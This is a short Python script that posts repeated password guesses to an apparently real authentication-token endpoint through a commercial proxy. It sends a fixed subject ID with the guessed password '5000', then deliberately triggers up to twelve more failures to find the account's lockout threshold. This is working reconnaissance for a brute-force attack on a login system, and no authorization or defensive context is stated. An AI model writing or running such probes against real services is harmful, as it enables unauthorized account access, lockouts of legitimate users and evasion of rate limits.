import time
import requests

POLICY = "vrx2zeq3515h56pkzg02kjy9kc"
URL = "https://api.propertyboss.io/v1/auth/tokens"
proxies = {"http": "http://dc.oxylabs.io:8017", "https": "http://dc.oxylabs.io:8017"}

# One probe: does the policy passcode endpoint behave differently?
data = {"subject": POLICY, "password": "5000", "limit": "permits"}
r = requests.post(URL, data=data, proxies=proxies, timeout=30)
print("single probe ->", r.status_code, r.text[:200])

# Burn 12 failures to find its lock threshold/message
for i in range(12):
    r = requests.post(URL, data=data, proxies=proxies, timeout=30)
    print(f"attempt {i+2}: {r.status_code} {r.text[:120]}")
    if r.status_code == 403:
        break
    time.sleep(1)
